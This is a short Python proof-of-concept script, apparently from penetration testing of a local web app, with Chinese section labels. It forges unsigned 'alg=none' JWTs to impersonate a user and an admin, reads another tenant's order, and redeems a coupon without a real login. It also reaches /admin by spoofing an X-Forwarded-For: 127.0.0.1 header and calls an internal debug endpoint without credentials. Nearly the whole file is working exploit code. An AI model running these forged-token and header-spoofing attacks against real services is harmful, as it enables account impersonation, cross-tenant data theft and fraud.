import json, base64, urllib.request, urllib.error
BASE="http://127.0.0.1:8899"
def b64u(d): return base64.urlsafe_b64encode(d).decode().rstrip("=")
def mk(h,p): return b64u(json.dumps(h,separators=(",",":")).encode())+"."+b64u(json.dumps(p,separators=(",",":")).encode())+"."
def req(method,path,body=None,token=None,headers=None):
    data=json.dumps(body).encode() if body is not None else None
    r=urllib.request.Request(BASE+path,data=data,method=method)
    r.add_header("Content-Type","application/json")
    if token: r.add_header("Authorization","Bearer "+token)
    for k,v in (headers or {}).items(): r.add_header(k,v)
    try:
        with urllib.request.urlopen(r,timeout=5) as resp: return resp.status,resp.read().decode()
    except urllib.error.HTTPError as e: return e.code,e.read().decode()

print("=== 跨租户写/读：伪造 sub=alice(tenant t1) 读 bob 租户订单 ===")
t=mk({"alg":"none","typ":"JWT"},{"sub":"alice","role":"user","tenant":"t1"})
print("orders/2:",req("GET","/api/orders/2",token=t)[1].replace("\n",""))

print("\n=== 伪造 root 凭 alg=none 核销券(无需真实登录) ===")
t2=mk({"alg":"none"},{"sub":"root","role":"admin","tenant":"t0"})
print(req("POST","/api/coupon/redeem",{"code":"WELCOME50"},token=t2))

print("\n=== /admin 无 token 但 XFF=127.0.0.1 (确认基线) ===")
print(req("GET","/admin",headers={"X-Forwarded-For":"127.0.0.1"})[1].replace("\n",""))

print("\n=== /api/internal/debug 直连(无内部token) ===")
print(req("GET","/api/internal/debug"))
